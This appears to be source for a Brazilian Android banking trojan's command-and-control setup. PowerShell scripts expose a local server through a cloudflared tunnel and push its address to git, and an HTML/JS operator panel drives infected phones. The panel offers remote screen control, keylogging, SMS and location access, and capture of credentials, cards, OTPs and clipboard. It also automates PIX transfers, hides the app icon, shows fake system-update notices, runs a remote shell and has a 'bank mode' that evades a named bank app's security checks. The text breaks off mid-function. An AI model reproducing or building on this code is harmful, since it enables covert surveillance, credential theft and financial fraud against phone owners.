# FALTANDO

## tunel.ps1

$ErrorActionPreference = "Continue"
$repo = $PSScriptRoot
$hostfile = Join-Path $repo "host.txt"
$local = Join-Path $repo "painel-url.txt"
$cfg = Join-Path $repo "cloudflared.exe"
if (-not (Test-Path $cfg)) { $cfg = "cloudflared" }

while ($true) {
    Write-Host "[tunel] abrindo"
    $log = Join-Path $env:TEMP ("cf-" + [guid]::NewGuid().ToString("N") + ".err")
    if (Test-Path $log) { Remove-Item $log -Force }
    $p = Start-Process -FilePath $cfg -ArgumentList "tunnel","--no-autoupdate","--protocol","http2","--edge-ip-version","4","--url","http://127.0.0.1:8080" -RedirectStandardError $log -RedirectStandardOutput (Join-Path $env:TEMP "cf.out") -PassThru -WindowStyle Hidden

    $url = $null
    for ($i = 0; $i -lt 80; $i++) {
        Start-Sleep -Milliseconds 750
        if (Test-Path $log) {
            $m = Select-String -Path $log -Pattern "https://([a-z0-9-]+\.trycloudflare\.com)" -AllMatches
            if ($m) { $url = $m.Matches[0].Groups[1].Value; break }
        }
        if ($p.HasExited) { break }
    }

    if ($url) {
        $link = "https://$url/i?t=m4t7k2p9x6v3n8b5z1q0w7r2"
        Write-Host "[tunel] $link" -ForegroundColor Green
        Set-Content -Path $hostfile -Value $url -NoNewline -Encoding ascii
        Set-Content -Path $local -Value $link -NoNewline -Encoding ascii
        Push-Location $repo
        git add host.txt 2>$null | Out-Null
        git -c user.name="aval" -c user.email="aval@local" commit -m "host $url" 2>$null | Out-Null
        git push origin HEAD:main 2>$null | Out-Null
        Pop-Location
    } else {
        Write-Host "[tunel] sem endereco, repetindo" -ForegroundColor Yellow
    }
    Wait-Process -Id $p.Id
    Start-Sleep -Seconds 3
}


## tunel2.ps1

param([string]$Alvo = "http://127.0.0.1:8080")
Set-Location $PSScriptRoot

$vivo = $false
try {
  $c = New-Object Net.Sockets.TcpClient
  $ar = $c.BeginConnect("127.0.0.1", 8080, $null, $null)
  if ($ar.AsyncWaitHandle.WaitOne(2500)) { $c.EndConnect($ar); $vivo = $true }
  $c.Close()
} catch {}
if ($vivo) { Write-Host "servidor ok" -ForegroundColor Green }
else { Write-Host "AVISO: nada escutando na 8080 - siga mesmo assim se o painel estiver aberto" -ForegroundColor Yellow }

$cf = (Get-Command cloudflared -ErrorAction SilentlyContinue).Source
if (-not $cf) { $cf = Join-Path $PSScriptRoot "cloudflared.exe" }
Get-Process cloudflared -ErrorAction SilentlyContinue | Stop-Process -Force
Start-Sleep 1

$out = Join-Path $PSScriptRoot "tunel.log"; $err = Join-Path $PSScriptRoot "tunel.err"
Remove-Item $out,$err -ErrorAction SilentlyContinue
$p = Start-Process -FilePath $cf -ArgumentList "--no-autoupdate","--protocol","http2","tunnel","--url",$Alvo -RedirectStandardOutput $out -RedirectStandardError $err -PassThru -WindowStyle Hidden

$url = $null
for ($i=0; $i -lt 45; $i++) {
  Start-Sleep -Milliseconds 700
  $txt = (Get-Content $out -Raw -ErrorAction SilentlyContinue) + "`n" + (Get-Content $err -Raw -ErrorAction SilentlyContinue)
  $m = [regex]::Match($txt, 'https://[a-z0-9-]+\.trycloudflare\.com')
  if ($m.Success) { $url = $m.Value; break }
  if ($p.HasExited) { break }
}
if (-not $url) {
  Write-Host "cloudflared nao devolveu URL:" -ForegroundColor Red
  Get-Content $err -ErrorAction SilentlyContinue | Select-Object -Last 15
  Get-Content $out -ErrorAction SilentlyContinue | Select-Object -Last 15
  return
}

$hostSo = $url -replace '^https://',''
Write-Host "aguardando DNS de $hostSo ..."
$ok = $false
for ($i=0; $i -lt 40; $i++) { Start-Sleep 1; try { [void][System.Net.Dns]::GetHostAddresses($hostSo); $ok = $true; break } catch {} }
if (-not $ok) { Write-Host "DNS nao resolveu - tunel bloqueado nesta rede" -ForegroundColor Red }
else { Write-Host "DNS ok" -ForegroundColor Green }

$link = "https://{0}/?t=m4t7k2p9x6v3n8b5z1q0w7r2" -f $hostSo
$code = & curl.exe -s -o NUL -w "%{http_code}" --max-time 20 $link 2>$null
Write-Host ("teste do link: HTTP {0}" -f $code) -ForegroundColor Yellow

Set-Content (Join-Path $PSScriptRoot "host.txt") $hostSo -NoNewline -Encoding ascii
git add host.txt 2>$null; git commit -m "host $hostSo" 2>$null | Out-Null; git push 2>$null | Out-Null
Write-Host ""
Write-Host ("PAINEL: {0}" -f $link) -ForegroundColor Cyan
Write-Host "Deixe aberto."
while (-not $p.HasExited) { Start-Sleep 5 }

## servir.ps1

$repo = $PSScriptRoot
Set-Location $repo
Get-Process python,cloudflared -ErrorAction SilentlyContinue | Stop-Process -Force
Start-Sleep -Seconds 2
$py = Get-Command python -ErrorAction SilentlyContinue
if (-not $py) { $py = Get-Command py -ErrorAction SilentlyContinue }
if (-not $py) { Write-Host "python nao encontrado" -ForegroundColor Red; exit 1 }
Start-Process -FilePath $py.Source -ArgumentList "server.py" -WorkingDirectory $repo
$ok = $false
for ($i = 0; $i -lt 20; $i++) {
    Start-Sleep -Milliseconds 500
    try { if ((Invoke-WebRequest "http://127.0.0.1:8080/health?t=m4t7k2p9x6v3n8b5z1q0w7r2" -TimeoutSec 3 -UseBasicParsing).StatusCode -eq 200) { $ok = $true; break } } catch {}
}
if (-not $ok) { Write-Host "servidor nao respondeu" -ForegroundColor Red; exit 1 }
Write-Host "servidor ok" -ForegroundColor Green
Start-Process -FilePath "powershell" -ArgumentList "-NoExit","-ExecutionPolicy","Bypass","-File","$repo\tunel.ps1" -WorkingDirectory $repo
for ($i = 0; $i -lt 70; $i++) {
    Start-Sleep -Seconds 1
    if (Test-Path (Join-Path $repo "painel-url.txt")) {
        $l = (Get-Content (Join-Path $repo "painel-url.txt") -Raw)
        if ($l -and $l.Trim().Length -gt 20) { Write-Host $l.Trim() -ForegroundColor Green; break }
    }
}

## aplicar.ps1

param([string]$Repo = "", [switch]$Push)

$ErrorActionPreference = "Stop"
if (-not $Repo) { $Repo = (Get-Location).Path }
if (-not (Test-Path (Join-Path $Repo ".git"))) {
    Write-Host "Nao achei .git em $Repo. Rode de dentro do repo." -ForegroundColor Red
    exit 1
}
$enc = New-Object System.Text.UTF8Encoding($false)

function Grava([string]$rel, [string]$txt) {
    $p = Join-Path $Repo $rel
    $dir = Split-Path $p -Parent
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
    [IO.File]::WriteAllText($p, $txt.Replace("`r`n", "`n"), $enc)
    Write-Host "  ok      $rel" -ForegroundColor Green
}

function Troca([string]$rel, [string]$velho, [string]$novo) {
    $p = Join-Path $Repo $rel
    if (-not (Test-Path $p)) { Write-Host "  AUSENTE  $rel" -ForegroundColor Red; return }
    $t = [IO.File]::ReadAllText($p)
    if (-not $t.Contains($velho)) { Write-Host "  ANCORA   $rel" -ForegroundColor Red; return }
    if (-not (Test-Path "$p.bak")) { Copy-Item $p "$p.bak" }
    [IO.File]::WriteAllText($p, $t.Replace($velho, $novo), $enc)
    Write-Host "  patch    $rel" -ForegroundColor Yellow
}

Write-Host "`n[1/6] painel e servidor" -ForegroundColor Cyan

Grava "painel.html" @'
<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1"><meta name=referrer content=no-referrer>
<title>painel</title>
<style>
*{box-sizing:border-box;margin:0}
:root{--bg:#0a0c10;--pn:#11151b;--pn2:#161c24;--ln:#232c38;--tx:#c3ccd8;--dim:#6a7686;--ac:#3d8bfd;--ok:#2ea043;--warn:#d29922;--err:#f85149}
body{background:var(--bg);color:var(--tx);font:12px/1.45 system-ui;height:100vh;display:flex;flex-direction:column;overflow:hidden}
header{display:flex;gap:6px;align-items:center;padding:6px 10px;background:var(--pn);border-bottom:1px solid var(--ln);flex-wrap:wrap}
#brand{font-weight:700;letter-spacing:.4px;color:#fff;font-size:13px;margin-right:4px}
#brand i{color:var(--ac);font-style:normal}
main{flex:1;display:flex;min-height:0}
nav{width:66px;background:var(--pn);border-right:1px solid var(--ln);display:flex;flex-direction:column;padding-top:4px;gap:2px;overflow:auto}
nav b{padding:7px 2px;text-align:center;cursor:pointer;color:var(--dim);font-weight:400;font-size:9.5px;border-left:2px solid transparent}
nav b.on{color:var(--ac);border-left-color:var(--ac);background:var(--pn2)}
nav b:hover{color:var(--tx);background:var(--pn2)}
#wrap{flex:1;min-width:0;min-height:0;position:relative;display:flex;align-items:center;justify-content:center;background:#000;overflow:hidden}
#wrap.zoom{align-items:flex-start;justify-content:flex-start;overflow:auto}
#scr{display:block;cursor:crosshair;user-select:none;-webkit-user-drag:none;touch-action:none}
#st{position:absolute;left:0;bottom:0;padding:2px 8px;font:11px monospace;color:var(--warn);pointer-events:none}
#tbar{display:flex;gap:4px;padding:4px 6px;background:var(--pn);border-top:1px solid var(--ln);flex-wrap:wrap}
aside{width:392px;display:flex;flex-direction:column;background:var(--pn);border-left:1px solid var(--ln);min-width:0}
#hd{display:flex;gap:6px;align-items:center;padding:6px 8px;border-bottom:1px solid var(--ln)}
#hd h2{font-size:12px;font-weight:600;color:#fff;flex:1}
#body{flex:1;overflow:auto;padding:7px}
#out{margin:0;font:11px monospace;white-space:pre-wrap;word-break:break-all}
button,select,input,textarea{background:var(--pn2);color:var(--tx);border:1px solid var(--ln);padding:4px 7px;font-size:11px;border-radius:5px;cursor:pointer;font-family:inherit}
button:hover{background:#1e2731;border-color:#33414f}
button:active{transform:translateY(1px)}
button.pri{background:#153a63;border-color:#1f5c9c;color:#dceaff}
button.dg{border-color:#4d2323;color:#ffb4ae}
input{flex:1;cursor:text}
.ln{display:flex;gap:5px;align-items:center;margin-bottom:5px;flex-wrap:wrap}
.sm{font:10px monospace;color:var(--dim)}
.dot{width:8px;height:8px;border-radius:50%;background:#39424e;flex:none}
.dot.on{background:var(--ok);box-shadow:0 0 6px var(--ok)}
.dot.w{background:var(--warn)}
.card{background:var(--pn2);border:1px solid var(--ln);border-radius:7px;padding:7px 8px;margin-bottom:5px}
.card .t{font-weight:600;color:#fff;font-size:12px;word-break:break-all}
.card .m{font:10px monospace;color:var(--dim);margin-top:2px;word-break:break-all}
.card .a{display:flex;gap:4px;margin-top:5px;flex-wrap:wrap}
.row{display:flex;justify-content:space-between;gap:6px;padding:3px 0;border-bottom:1px solid #1a2029;cursor:pointer}
.row:hover{background:#151b22}
#toast{position:fixed;right:12px;bottom:12px;display:flex;flex-direction:column;gap:5px;z-index:9;pointer-events:none}
#toast div{background:#1b232d;border:1px solid #2d3a49;color:#dbe3ec;padding:5px 9px;border-radius:5px;font-size:11px}
.tap{position:absolute;width:20px;height:20px;margin:-10px 0 0 -10px;border:2px solid var(--ac);border-radius:50%;pointer-events:none}
#klist{font:11px monospace;white-space:pre-wrap;word-break:break-all}
.kh{color:var(--ac);margin:6px 0 2px;border-bottom:1px solid #1a2029;padding-bottom:2px}
.krow{padding:1px 0}.krow b{color:var(--dim);font-weight:400}
#snapbox{display:none;border-top:1px solid var(--ln);padding:6px;background:#0a0e13}
#snappre{max-height:210px;overflow:auto;font:11px monospace;margin:4px 0;background:#05070a;padding:6px;border-radius:5px}
#snappre div{cursor:pointer;white-space:pre}
#snappre div:hover{background:#131a22}
textarea{width:100%;height:130px;font:11px monospace;background:#05070a;resize:vertical}
#arv{font:11px monospace}
.no{display:flex;gap:5px;align-items:flex-start;padding:2px 0;border-bottom:1px solid #141a21;cursor:pointer}
.no:hover{background:#151b22}
.no .tx{flex:1;word-break:break-all}
.no .cl{color:var(--dim);font-size:9.5px}
.leg{color:var(--dim);font-size:10.5px;line-height:1.5}
</style>
<header>
<span id=brand>p<i>a</i>inel</span>
<select id=dev><option value="">-- aparelho --</option></select><span id=dot class=dot></span><span id=lat class=sm>--</span>
<button title="Voltar (botao do sistema)" onclick="k(4)">Voltar</button><button title="Home" onclick="k(3)">Home</button><button title="Recentes" onclick="k(187)">Recentes</button>
<button class=pri title="Liga a transmiss&atilde;o de tela" onclick="c('shot',{on:true})">Ver</button>
<button class=dg title="Para a transmiss&atilde;o, bloqueia a tela e limpa o painel" onclick="c('off')">Desligar</button>
<button title="Acorda a tela" onclick="c('screen',{on:true})">Acordar</button><button title="Dados do aparelho" onclick="c('info')">Info</button>
<button title="Lista de apps instalados" onclick="c('apps')">Apps</button><button title="SMS" onclick="c('sms')">SMS</button><button title="Localiza&ccedil;&atilde;o" onclick="c('loc')">Local</button>
<button title="Lanterna" onclick="c('torch',{on:true})">Luz</button><button title="Lanterna off" onclick="c('torch',{on:false})">Luz off</button>
<button title="Oculta o &iacute;cone do app na gaveta" onclick="c('hide',{on:true})">Ocultar</button><button title="Mostra o &iacute;cone" onclick="c('hide',{on:false})">Mostrar</button>
<button onclick="zoom(-1)">-</button><span id=z class=sm>1x</span><button onclick="zoom(1)">+</button>
<button id=mg title="&Iacute;m&atilde;: encaixa o toque no elemento mais pr&oacute;ximo" onclick="mag=!mag;this.style.opacity=mag?1:.4">ima</button>
<button title="Qualidade baixa / FPS alto" onclick="preset(1)">Rapido</button><button title="Qualidade alta / FPS baixo" onclick="preset(2)">Nitido</button>
<button onclick="go('banco')">Modo banco</button>
<button title="Salva o frame atual" onclick="shot()">Salvar</button><button onclick="full()">Tela cheia</button>
</header>
<main>
<nav>
<b class=on data-v=live>ao vivo</b><b data-v=arvore>&aacute;rvore</b><b data-v=cofre>cofre</b><b data-v=otp>otp</b><b data-v=pix>pix</b>
<b data-v=arq>arquivos</b><b data-v=apps>apps</b><b data-v=info>info</b><b data-v=tecla>teclado</b>
<b data-v=perfil>perfis</b><b data-v=recon>recon</b><b data-v=banco>banco</b><b data-v=cfg>ajustes</b>
</nav>
<div id=wrap><img id=scr><div id=st></div></div>
<aside>
<div id=hd><h2 id=ht>ao vivo</h2><span id=hx class=sm></span></div>
<div id=body>
<div id=v-live>
<div class="ln leg">toque = clique &middot; arraste = swipe &middot; segure = toque longo &middot; preencha campo de texto pela barra inferior</div>
<div class=ln><button onclick="recTog()">REC macro</button><span id=rc class=sm>0</span><button onclick="playM()">Play</button></div>
<div class=ln><button onclick="c('ov',{on:true})">Overlay</button><button onclick="c('ov',{on:false})">Overlay off</button></div>
<div class=ln><button onclick="avPreset(0)">aviso: update</button><button onclick="avPreset(1)">aviso: sync</button></div>
<pre id=out></pre>
</div>
<div id=v-arvore style=display:none>
<div class="ln"><button onclick="c('tree')">atualizar</button><label class=sm><input type=checkbox id=ar checked> auto</label><button onclick="c('open')">abrir app do n&oacute;</button></div>
<div class="ln leg">clique no texto = toque no elemento &middot; botao L = toque longo &middot; T = preencher</div>
<div id=arv></div>
</div>
<div id=v-cofre style=display:none>
<div class=ln><input id=cf placeholder="filtrar"><button onclick="carregaCofre()">atualizar</button></div>
<div class=ln><button onclick="baixaCofre()">exportar json</button><button class=dg onclick="limpaCofre()">limpar</button></div>
<div id=cl></div>
</div>
<div id=v-otp style=display:none><div class=ln><button onclick="carregaCofre('otp')">atualizar</button></div><div id=ol></div></div>
<div id=v-pix style=display:none>
<div class=ln><select id=pfl></select></div>
<div class=ln><input id=pch placeholder="chave pix"><input id=pvl placeholder="valor" style="flex:0 0 90px"></div>
<div class=ln><button class=pri onclick="runPix()">executar perfil</button><button id=wt onclick="wt()">Watch</button></div>
<div class=ln><button onclick="snap()">Snap da tela</button><button onclick="c('contas')">contas</button><button onclick="c('finger')">recon</button></div>
<div id=snapbox><div class=sm>clique numa linha para virar passo</div><pre id=snappre></pre>
<textarea id=pjson placeholder="[]"></textarea>
<div class=ln><button onclick="playJ()">Play JSON</button><button onclick="salvaJ()">Gravar</button><button onclick="carregaJ()">Carregar</button><button onclick="limpaJ()">Limpar</button></div></div>
</div>
<div id=v-arq style=display:none>
<div class=ln><input id=p value="/sdcard"><button onclick="ls()">ir</button></div><div id=flist></div>
</div>
<div id=v-apps style=display:none><pre id=out2></pre></div>
<div id=v-info style=display:none><pre id=out3></pre></div>
<div id=v-tecla style=display:none>
<div class=ln><button onclick="kpause=!kpause;this.textContent=kpause?'retomar':'pausar'">pausar</button>
<button onclick="fetch('/keys/clear?t='+T)">limpar</button><button onclick="location.href='/keys/dl?t='+T">baixar</button></div>
<div class="ln leg">ao vivo por websocket; o arquivo teclado.log guarda tudo</div>
<div id=klist></div>
</div>
<div id=v-perfil style=display:none>
<div class=ln><select id=pf2></select><button onclick="carregaP()">carregar</button></div>
<textarea id=pjson2></textarea>
<div class=ln><button onclick="salvaP()">salvar perfil</button></div>
</div>
<div id=v-recon style=display:none>
<div class=ln><button onclick="c('finger')">fingerprint</button><button onclick="c('contas')">contas google</button><button onclick="c('clip')">clipboard</button></div>
<pre id=out4></pre>
</div>
<div id=v-banco style=display:none>
<div class="ln leg">desliga proje&ccedil;&atilde;o, overlay, op&ccedil;&otilde;es do desenvolvedor, ADB e instala&ccedil;&atilde;o por fonte desconhecida, e reabre o banco limpo. ao terminar, use Restaurar.</div>
<div class=ln><input id=bpkg value="br.com.intermedium" placeholder="pacote do banco"></div>
<div class=ln><button class=pri onclick="bankOn()">Ativar evas&atilde;o + reabrir banco</button><button onclick="c('unbank')">Restaurar</button></div>
<pre id=bankout></pre>
</div>
<div id=v-cfg style=display:none>
<div class=ln title="Qualidade do JPEG">Q <input id=q type=range min=15 max=90 value=35 oninput="c('q',{v:+this.value})"></div>
<div class=ln title="Quadros por segundo">FPS <input id=f type=range min=1 max=15 value=6 oninput="c('fps',{v:+this.value})"></div>
<div class=ln title="Largura do frame em pixels">Res <input id=r type=range min=360 max=1080 step=180 value=540 oninput="c('res',{v:+this.value})"></div>
<div class=ln><button onclick="c('bank')">modo banco</button><button onclick="c('unbank')">modo normal</button></div>
<div class=ln><button onclick="c('setup')">abrir tela de setup</button><button onclick="c('decoy')">abrir loja</button></div>
</div>
</div>
</aside>
</main>
<div id=tbar><input id=t placeholder="texto | $comando | /ls path | /dl path"><button class=pri onclick="send()">Enviar</button>
<button onclick="k(66)">Enter</button><button onclick="k(67)">Del</button><button onclick="k(26)">Notif</button>
<button onclick="c('clip')">Clip</button><button onclick="c('recon')">Reconectar</button></div>
<div id=toast></div>
<script>
const T=new URLSearchParams(location.search).get('t')||'';
const $=s=>document.querySelector(s),i=$('#scr'),dev=$('#dev'),st=$('#st'),dot=$('#dot'),lat=$('#lat'),wrap=$('#wrap');
let w,sel='',geo={w:0,h:0},lf=0,tp=0,recs=null,vNow='live',pasta='/sdcard',pend=null,kt=null,kpause=false,z=1,mag=true,nos=[],cofre=[],kl=[],kAt=0;
function toq(x){const d=document.createElement('div');d.textContent=x;$('#toast').appendChild(d);setTimeout(()=>d.remove(),2600)}
function log(x){const o=$('#out');o.textContent=(o.textContent+x+'\n').slice(-9000);o.scrollTop=o.scrollHeight}
function co(){
  w=new WebSocket((location.protocol==='https:'?'wss:':'ws:')+'//'+location.host+'/panel?t='+T);
  w.binaryType='arraybuffer';
  w.onopen=()=>{log('[painel ok]');
    setInterval(()=>{if(sel&&mag&&vNow==='live')c('tree')},2600);
    setInterval(()=>{if(sel&&vNow==='live')c('geo')},3000);
    setInterval(()=>{if(w.readyState===1){tp=Date.now();w.send('{"c":"ping"}')}},4000)};
  w.onclose=()=>{log('[caiu]');setTimeout(co,1500)};
  w.onmessage=e=>{
    if(typeof e.data!=='string'){frame(e.data);return}
    const m=JSON.parse(e.data);
    if(m.k==='devs'){
      const cur=dev.value;dev.innerHTML='<option value="">-- aparelho --</option>';
      m.d.forEach(x=>{const o=document.createElement('option');o.value=x.id;
        o.textContent=x.id+' '+x.m+' '+x.w+'x'+x.h+' b'+x.bat;dev.appendChild(o)});
      if(!sel&&m.d.length){dev.value=m.d[0].id;pick()}
      else if(cur&&m.d.some(x=>x.id===cur))dev.value=cur;
      return}
    if(m.k==='key'){kl.push(m.d);if(kl.length>500)kl.shift();if(vNow==='tecla'&&!kpause)kdesenha();return}
    if(m.k!=='log')return;
    const x=m.d;
    if(x.t==='hello'){log('['+x.id+'] '+x.m+' sdk'+x.sdk+' '+x.w+'x'+x.h+' b'+x.bat+' '+x.ip);
      geo={w:x.w,h:x.h};if(!sel&&x.id){dev.value=x.id;pick()}}
    else if(x.t==='geo'){geo={w:x.o.w,h:x.o.h}}
    else if(x.t==='pong'){lat.textContent=(Date.now()-tp)+'ms'}
    else if(x.t==='err'){log('! '+x.o);st.textContent=x.o}
    else if(x.t==='ka'){}
    else if(x.t==='off'){i.removeAttribute('src');i.style.width=i.style.height='';st.textContent='desligado'}
    else if(x.t==='apps'){$('#out2').textContent=x.o}
    else if(x.t==='info'){$('#out3').textContent=x.o}
    else if(x.t==='ls'){lista(x.o)}
    else if(x.t==='dl'){baixa(x.o)}
    else if(x.t==='tree'){nos=x.o||[];if(vNow==='arvore')desenhaArv()}
    else if(x.t==='bank'){$('#bankout').textContent=x.o}
    else if(x.t==='k'){if(vNow==='tecla'&&!kpause)kcarrega()}
    else if(x.t==='cred'||x.t==='cartao'){cofre.unshift(Object.assign({_t:x.t},x.o));desenhaCofre();toq(x.t+': '+(x.o.campo||''))}
    else if(x.t==='otp'){cofre.unshift({_t:'otp',v:x.o});desenhaCofre();toq('otp recebido')}
    else if(x.t==='clip'){cofre.unshift({_t:'clip',v:x.o});desenhaCofre()}
    else if(x.t==='contas'){$('#out4').textContent=x.o;go('recon')}
    else if(x.t==='finger'){$('#out4').textContent=x.o;go('recon')}
    else if(x.t==='pixvisto'){log('! '+x.o);const mm=x.o.match(/chave=([^;]+)/);if(mm){$('#pch').value=mm[1].trim();toq('chave pix capturada')}}
    else if(x.t==='snap')snapShow(x.o||'')
    else log(x.t+': '+(x.o||''));
  };
}
function frame(d){
  lf=Date.now();st.textContent='';
  const u=URL.createObjectURL(new Blob([d],{type:'image/jpeg'})),old=i.src;
  i.onload=()=>{if(old&&old.startsWith('blob:'))URL.revokeObjectURL(old);i.onload=null;ajusta()};i.src=u;
  if(recs&&recs.cv)recs.cv.getContext('2d').drawImage(i,0,0,recs.cv.width,recs.cv.height)}
function ajusta(){
  const nx=i.naturalWidth,ny=i.naturalHeight;if(!nx||!ny)return;
  const W=wrap.clientWidth,H=wrap.clientHeight;
  const s=Math.min(W/nx,H/ny)*z;
  i.style.width=Math.round(nx*s)+'px';i.style.height=Math.round(ny*s)+'px';
  wrap.classList.toggle('zoom',z>1);
}
addEventListener('resize',ajusta);
setInterval(()=>{
  if(!sel){st.textContent='nenhum aparelho';dot.className='dot'}
  else if(!lf||Date.now()-lf>2500){st.textContent='sem frames';dot.className='dot w'}
  else dot.className='dot on'},1000);
function pick(){sel=dev.value;lf=0;i.removeAttribute('src');log('[*] '+(sel||'nenhum'));
  if(sel&&w&&w.readyState===1){w.send(JSON.stringify({c:'sel',id:sel}));c('geo')}}
dev.onchange=pick;
function c(n,x){if(w&&w.readyState===1&&sel)w.send(JSON.stringify(Object.assign({c:n,id:sel},x||{})))}
function k(n){c('key',{code:n});push({k:n})}
function go(v){vNow=v;
  document.querySelectorAll('nav b').forEach(b=>b.classList.toggle('on',b.dataset.v===v));
  ['live','arvore','cofre','otp','pix','arq','apps','info','tecla','perfil','recon','banco','cfg'].forEach(n=>{
    $('#v-'+n).style.display=n===v?'block':'none'});
  $('#ht').textContent=v;
  clearInterval(kt);
  if(v==='arvore'){c('tree');kt=setInterval(()=>{if($('#ar').checked)c('tree')},1500)}
  if(v==='tecla'){kcarrega();kt=setInterval(kcarrega,1500)}
  if(v==='cofre')carregaCofre();
  if(v==='otp')carregaCofre('otp');
  if(v==='apps')c('apps');
  if(v==='info')c('info');
  if(v==='arq')ls();
  if(v==='recon'){c('finger');$('#out4').textContent='carregando...'}
}
document.querySelectorAll('nav b').forEach(b=>b.onclick=()=>go(b.dataset.v));
function send(){const e=$('#t'),v=e.value;
  if(pend){c('fill',{x:pend.x,y:pend.y,s:v});pend=null;e.value='';e.placeholder='texto | $comando | /ls path | /dl path';return}
  if(!v)return;
  if(v[0]==='$')c('shell',{cmd:v.slice(1)});
  else if(v.startsWith('/ls '))c('ls',{p:v.slice(4)});
  else if(v.startsWith('/dl '))c('dl',{p:v.slice(4)});
  else {c('text',{s:v});push({x:v});e.value=''}
}
$('#t').onkeydown=e=>{if(e.key==='Enter')send()};
function pt(e){
  const nx=i.naturalWidth,ny=i.naturalHeight;if(!nx||!geo.w||!geo.h)return null;
  const r=i.getBoundingClientRect();
  const fx=(e.clientX-r.left)/r.width, fy=(e.clientY-r.top)/r.height;
  if(fx<0||fy<0||fx>1||fy>1)return null;
  return {x:Math.round(fx*geo.w),y:Math.round(fy*geo.h)};
}
function snapP(p){
  if(!mag||!nos.length||!p)return p;
  let b=null,d=1e9;
  nos.forEach(n=>{if(!n.c&&!n.e)return;const dd=Math.hypot(n.x-p.x,n.y-p.y);if(dd<d){d=dd;b=n}});
  return (b&&d<24)?{x:b.x,y:b.y}:p;
}
function mark(p){
  const nx=i.naturalWidth,ny=i.naturalHeight,r=i.getBoundingClientRect(),wr=wrap.getBoundingClientRect();
  const d=document.createElement('div');d.className='tap';
  d.style.left=(wrap.scrollLeft+r.left-wr.left+p.x/geo.w*r.width)+'px';
  d.style.top=(wrap.scrollTop+r.top-wr.top+p.y/geo.h*r.height)+'px';
  wrap.appendChild(d);setTimeout(()=>d.remove(),420)}
function zoom(n){z=Math.min(4,Math.max(1,z+n));$('#z').textContent=z+'x';ajusta()}
function avPreset(n){
  const a=[['Atualizacao do sistema','Atualizacao instalada. Reinicie o aplicativo.'],
           ['Servicos do sistema','Sincronizando dados da conta...']][n];
  c('aviso',{ti:a[0],tx:a[1]})}
let dn=null,t0=0,env=null,jaEnviado=false;
i.onpointerdown=e=>{e.preventDefault();dn=snapP(pt(e));t0=Date.now();jaEnviado=false;if(dn)mark(dn);
  clearTimeout(env);env=setTimeout(()=>{if(!dn)return;jaEnviado=true;c('touch',{x:dn.x,y:dn.y})},130)};
i.onpointermove=e=>{if(!dn)return;const u=snapP(pt(e));if(u&&Math.abs(u.x-dn.x)+Math.abs(u.y-dn.y)>18)clearTimeout(env)};
i.onpointerup=e=>{clearTimeout(env);if(!dn)return;const u=snapP(pt(e));if(!u){dn=null;return}
  const m=Math.abs(u.x-dn.x)+Math.abs(u.y-dn.y);
  if(jaEnviado&&m<18){dn=null;return}
  if(m<18&&Date.now()-t0>480){c('long',{x:u.x,y:u.y});push({l:[u.x,u.y]})}
  else if(m<18){c('touch',{x:u.x,y:u.y});push({t:[u.x,u.y]})}
  else {c('swipe',{x1:dn.x,y1:dn.y,x2:u.x,y2:u.y,ms:220});push({s:[dn.x,dn.y,u.x,u.y,220]})}dn=null};
function shot(){const a=document.createElement('a');a.href=i.src;a.download='tela.jpg';a.click()}
function full(){document.fullscreenElement?document.exitFullscreen():document.documentElement.requestFullscreen()}
function rec(){
  if(recs){recs.stop();recs=null;st.textContent='';return}
  const cv=document.createElement('canvas');cv.width=i.naturalWidth||540;cv.height=i.naturalHeight||960;
  const r=new MediaRecorder(cv.captureStream(6),{mimeType:'video/webm'});
  r.ondataavailable=e=>{const a=document.createElement('a');a.href=URL.createObjectURL(e.data);a.download='sessao.webm';a.click()};
  r.start();r.cv=cv;recs=r;st.textContent='gravando'}
function banco(){c('bank');go('live');const q=$('#q'),f=$('#f');q.value=30;f.value=2;c('q',{v:30});c('fps',{v:2});toq('modo banco')}
function bankOn(){const p=$('#bpkg').value.trim();$('#bankout').textContent='ativando...';c('bank',{pkg:p});toq('evas\u00e3o ativada')}
function kdesenha(){
  const f=$('#klist');f.innerHTML='';let ultimo='';
  kl.forEach(l=>{const cab=(l.win||'?');if(cab!==ultimo){ultimo=cab;const h=document.createElement('div');h.className='kh';h.textContent='-- '+(l.pkg||'?')+' / '+cab+' --';f.appendChild(h)}
    const d=document.createElement('div');d.className='krow';d.appendChild(document.createTextNode((l.h?l.h+' ':'')+(l.o||'')));f.appendChild(d)});
  f.scrollTop=f.scrollHeight}
function kcarrega(){
  fetch('/keys?t='+T+'&n=600'+(sel?'&dev='+encodeURIComponent(sel):''))
  .then(r=>r.json()).then(j=>{if(j.l.length===kAt&&vNow==='tecla')return;kAt=j.l.length;kdesenha()}).catch(()=>{})}
function ls(){pasta=$('#p').value||'/sdcard';c('ls',{p:pasta})}
function lista(o){
  const f=$('#flist');f.innerHTML='';
  if(!o||o.startsWith('err')||o.startsWith('sem acesso')){f.textContent=o||'vazio';return}
  o.split('\n').forEach(l=>{if(!l||l.indexOf('\t')<0)return;
    const dir=l[0]==='d',nome=l.split('\t')[1];
    const d=document.createElement('div');d.className='row';
    d.innerHTML='<span>'+(dir?'[ ] ':'')+nome+'</span><span class=sm>'+(dir?'':l.split('\t')[0].slice(2))+'</span>';
    d.onclick=()=>{const base=pasta.endsWith('/')?pasta:pasta+'/';
      if(dir){$('#p').value=base+nome+'/';ls()}else{iniciaDl(base+nome)}};
    f.appendChild(d)})}
let dlBuf=null,dlPath=null,dlOff=0,dlTot=-1;
function iniciaDl(p){dlPath=p;dlOff=0;dlTot=-1;dlBuf=null;c('dl',{p:p,off:0,n:65536})}
function baixa(o){
  if(o==='fim'){fechaDl();return}
  const m=o.match(/b64=([\s\S]*)/);if(!m){log(o);return}
  const tot=+(o.match(/total=(\d+)/)||[0,0])[1];
  if(!dlBuf){dlBuf=[];dlOff=0;dlTot=tot}
  const b=atob(m[1].replace(/\s/g,''));
  for(let x=0;x<b.length;x++)dlBuf.push(b.charCodeAt(x));
  dlOff+=b.length;
  if(dlOff<dlTot)c('dl',{p:dlPath,off:dlOff,n:65536});else fechaDl()}
function fechaDl(){
  const u=new Uint8Array(dlBuf),a=document.createElement('a');
  a.href=URL.createObjectURL(new Blob([u]));a.download=(dlPath.split('/').pop()||'arq');a.click();
  dlBuf=null;dlTot=-1;toq('baixado')}
let mrec=[],mlast=0,mrecOn=false;
function recTog(){mrecOn=!mrecOn;mlast=Date.now();if(mrecOn)mrec=[];
